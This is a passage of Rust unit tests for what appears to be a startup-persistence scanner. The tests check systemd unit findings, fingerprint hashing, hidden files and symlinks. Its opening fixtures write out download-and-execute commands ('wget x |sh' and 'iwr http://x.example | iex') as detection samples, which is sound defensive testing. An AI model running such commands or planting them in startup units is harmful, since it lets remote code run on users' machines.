                format!("{missing}/bash -c wget x |sh"),
                vec![
                    ProgramMissing,
                    InlineScript("bash".into()),
                    DownloadAndExecute,
                ],
            ),
            (
                "powershell.service",
                format!("{missing}/pwsh -c iwr http://x.example | iex"),
                vec![
                    ProgramMissing,
                    InlineScript("pwsh".into()),
                    DownloadAndExecute,
                ],
            ),
            ("relative.service", "tool".to_string(), vec![]),
        ] {
            let path = dir.join(file);
            fs::write(&path, format!("[Service]\nExecStart={exec}\n")).unwrap();
            let item = read_item(Source::SystemdUserUnit, &path).unwrap();
            assert_eq!(item.findings, expected, "{file}");
            let risk = expected.iter().map(Finding::risk).max().unwrap_or(Risk::Ok);
            assert_eq!(item.risk(), risk, "{file}");
        }
    }

    #[test]
    fn fingerprints_follow_the_definition_and_the_program() {
        let (_tmp, dir) = fixture();
        let program = dir.join("tool");
        let unit = dir.join("a.service");
        let write_unit = |extra: &str| {
            let text = format!("[Service]\nExecStart={}{extra}\n", program.display());
            fs::write(&unit, &text).unwrap();
            text
        };
        let state = || {
            let (item, _, hash) = collect_hashed(Source::SystemdUserUnit, &unit).unwrap();
            let report = PersistenceReport {
                items: vec![item],
                unreadable_locations: Vec::new(),
            };
            let definitions = hash.map(|h| (unit.clone(), h)).into_iter().collect();
            baseline::fingerprint(&report, &definitions).remove(0)
        };
        let text = write_unit("");
        // The program does not exist yet: unknown, so no combined hash.
        let missing = state();
        assert_eq!(
            missing.definition_hash,
            Some(*blake3::hash(text.as_bytes()).as_bytes())
        );
        assert_eq!(missing.program_hash, None);
        assert_eq!(missing.combined(), None);

        fs::write(&program, b"version 1").unwrap();
        let first = state();
        assert_eq!(
            first.program_hash,
            Some(*blake3::hash(b"version 1").as_bytes())
        );
        fs::write(&program, b"version 2").unwrap();
        assert_ne!(state().combined(), first.combined());
        fs::write(&program, b"version 1").unwrap();
        assert_eq!(state().combined(), first.combined());
        write_unit(" --changed");
        assert_ne!(state().combined(), first.combined());

        // A definition that is not read has no hash.
        fs::File::create(&unit)
            .unwrap()
            .set_len(MAX_DEFINITION_BYTES + 1)
            .unwrap();
        assert_eq!(state().definition_hash, None);
    }

    #[test]
    fn hidden_definition_and_program_are_reported_once() {
        let (_tmp, dir) = fixture();
        let path = dir.join(".x.service");
        fs::write(&path, "[Service]\nExecStart=/rustclean-fixture/.run\n").unwrap();
        let (item, detections) = collect_item(Source::SystemdUserUnit, &path).unwrap();
        let hidden = item.findings.iter().filter(|f| **f == Finding::HiddenFile);
        assert_eq!(hidden.count(), 1, "{:?}", item.findings);
        assert_eq!(detections.len(), item.findings.len());
    }

    #[test]
    fn every_startup_finding_maps_back_to_its_rule() {
        let findings = [
            Finding::ProgramMissing,
            Finding::UnusualLocation("w".into()),
            Finding::HiddenFile,
            Finding::InlineScript("sh".into()),
            Finding::DownloadAndExecute,
            Finding::Unreadable("e".into()),
            Finding::LinkToUnusualLocation("w".into()),
            Finding::NewSinceBaseline,
            Finding::ChangedSinceBaseline,
        ];
        assert_eq!(
            findings.len(),
            rule::RULES.len() + rule::BASELINE_RULES.len()
        );
        for finding in findings {
            let id = finding.rule().id;
            assert!(
                rule::RULES.iter().any(|(m, _)| m.id == id)
                    || rule::BASELINE_RULES.iter().any(|(m, _)| m.id == id)
            );
        }
    }

    /// The target does not need to exist: only the link text is used.
    #[cfg(unix)]
    #[test]
    fn linked_definition_into_an_unusual_location_rates_review() {
        let (_tmp, dir) = fixture();
        for (name, target, risk) in [
            ("temp", "/tmp/rustclean-fixture/a", Risk::Warning),
            ("downloads", "/rustclean-fixture/Downloads/a", Risk::Warning),
            ("hidden", "/rustclean-fixture/.stash/a", Risk::Warning),
            (
                "brew",
                "/opt/homebrew/opt/rustclean-fixture/a",
                Risk::Notice,
            ),
            (
                "systemd",
                "/usr/lib/systemd/user/rustclean-fixture",
                Risk::Notice,
            ),
            ("masked", "/dev/null", Risk::Notice),
        ] {
            let path = dir.join(format!("{name}.service"));
            std::os::unix::fs::symlink(target, &path).unwrap();
            let item = read_item(Source::SystemdUserUnit, &path).unwrap();
            assert_eq!(item.risk(), risk, "{name}: {:?}", item.findings);
            assert!(
                item.findings
                    .contains(&Finding::Unreadable(LINK_NOT_READ.into()))
            );
            assert!(item.program.is_none());
        }
    }

    /// A junction is a reparse point that needs no special privilege.
    #[cfg(windows)]
    #[test]
    fn junction_definition_is_listed_but_not_read() {
        let (_tmp, dir) = fixture();
        let real = dir.join("real");
        fs::create_dir(&real).unwrap();
        for ext in ["plist", "desktop", "service"] {
            let status = std::process::Command::new("cmd")
                .args(["/C", "mklink", "/J"])
                .arg(dir.join(format!("linked.{ext}")))
                .arg(&real)
                .status()
                .unwrap();
            assert!(status.success());
        }
        assert_listed_unread(&dir, "linked", LINK_NOT_READ);
    }
}
